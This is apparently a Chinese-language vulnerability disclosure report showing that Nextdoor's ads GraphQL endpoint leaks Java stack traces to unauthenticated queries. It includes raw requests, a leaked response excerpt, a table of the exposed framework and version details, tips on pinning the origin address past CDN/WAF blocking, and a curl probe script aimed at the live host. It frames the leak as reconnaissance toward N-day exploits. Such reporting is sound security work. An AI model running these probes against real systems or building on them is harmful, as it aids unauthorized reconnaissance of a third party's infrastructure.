# Nextdoor ads.nextdoor.com GraphQL 未认证 Java 堆栈泄露

## 前置条件
- 网络可达 `https://ads.nextdoor.com/graphql`（HTTPS/443）
- 无需任何 Cookie / Token / Authorization / 账号
- 本机若有 TUN / fake-IP DNS / 全局代理：curl 必须 `--noproxy '*'`；必要时先 DoH 取真实 A 再 `--resolve`
- 只发只读查询，不做任何写操作

## 复现步骤

### 步骤 1：最小匿名查询
```http
POST /graphql HTTP/1.1
Host: ads.nextdoor.com
Content-Type: application/json

{"query":"{__typename}"}
```

实测响应（节选，原始长度 19261 字节，HTTP 200）：
```json
{"errors":[{"cause":null,"stackTrace":[
  {"methodName":"getErrors","fileName":"AuthFailedGqlResult.java","lineNumber":23,
   "className":"com.nextdoor.np.graphql.AuthFailedGqlResult"},
  {"methodName":"writeInternal","fileName":"AbstractJackson2HttpMessageConverter.java","lineNumber":456,
   "className":"org.springframework.http.converter.json.AbstractJackson2HttpMessageConverter"},
  {"methodName":"doDispatch","fileName":"DispatcherServlet.java","lineNumber":1067,
   "className":"org.springframework.web.servlet.DispatcherServlet"},
  {"methodName":"doFilterInternal","fileName":"HandlerMappingResourceNameFilter.java","lineNumber":57,
   "className":"datadog.trace.instrumentation.springweb.HandlerMappingResourceNameFilter"},
  {"methodName":"invoke","fileName":"StandardHostValve.java","lineNumber":130,
   "className":"org.apache.catalina.core.StandardHostValve"},
  {"moduleName":"java.base","moduleVersion":"11.0.20","methodName":"run","fileName":"Thread.java","lineNumber":829,
   "className":"java.lang.Thread"}
 ],"extensions":{"errorCode":"no_tokens_present"},"message":"Authentication Error"}]}
```

### 步骤 2：交叉确认（排除偶发错误页）
```http
POST /graphql HTTP/1.1
Host: ads.nextdoor.com
Content-Type: application/json

{"query":"query{__schema{queryType{name}}}"}
```
同样返回 200 + 同一份完整 `stackTrace`，说明是**全局默认错误序列化配置**，任何匿名查询都会泄露。

## 判据
三条同时成立即为命中：
1. HTTP **200**（不是 401/403），`Content-Type: application/json`
2. body 是 `{"errors":[{...}]}`，`errors[0].stackTrace` 为非空数组
3. 每个栈帧含 `className` / `fileName` / `lineNumber`，且能看到应用自身包名 + `org.springframework.*` / `org.apache.catalina.*` / `datadog.trace.*` / `java.base`

## 从泄露内容中可获得的情报
| 维度 | 泄露内容 |
|---|---|
| Web 框架 | Spring MVC（`DispatcherServlet.doDispatch`）、`AbstractJackson2HttpMessageConverter` |
| 容器 | Tomcat（`org.apache.catalina.core.StandardHostValve`） |
| APM | Datadog Java agent（`datadog.trace.instrumentation.springweb.HandlerMappingResourceNameFilter`） |
| 运行时 | `java.base` / `moduleVersion: 11.0.20` |
| 应用内部结构 | `com.nextdoor.np.graphql.AuthFailedGqlResult`、方法 `getErrors`、内部错误码 `no_tokens_present` |
| 代码位置 | 精确到文件名 + 行号（AuthFailedGqlResult.java:23、DispatcherServlet.java:1067 等） |

用途：判定 graphql-java / Spring / Tomcat 世代，定位鉴权链位置，评估 Spring 系 N-day 适配性，指导后续字段级鉴权与批量查询测试。

## 失败时的常见原因
- **403 / 5xx HTML**：被 CDN/WAF 边缘拦截，或 Host/SNI 打错。先 DoH 拿真实 A，`--resolve` 钉住。
- **只回 `{"message":"Authentication Error"}` 无 stackTrace**：服务端已裁剪错误体，本泄漏不成立，勿硬写。
- **返回 Whitelabel HTML**：路由到了别的后端或 `Accept` 被改。
- **连接被本机 TUN 劫持**：加 `--noproxy '*'`；用不可达地址做阴性对照。

## 重要边界
introspection 在鉴权之前就被拒绝，**本漏洞不能直接拿到 schema**。第二条请求的价值仅在于证明"任何查询都进入同一泄露分支"，不能据此宣称 introspection 开放。

## 探测脚本
```bash
TARGET=https://ads.nextdoor.com/graphql
for q in '{__typename}' 'query{__schema{queryType{name}}}'; do
  echo "=== $q"
  curl.exe -sS --noproxy '*' -w '\n[HTTP %{http_code}] len=%{size_download}\n' \
    -H 'Content-Type: application/json' \
    --data-binary "{\"query\":\"$q\"}" \
    "$TARGET" | head -c 1200
  echo
done
```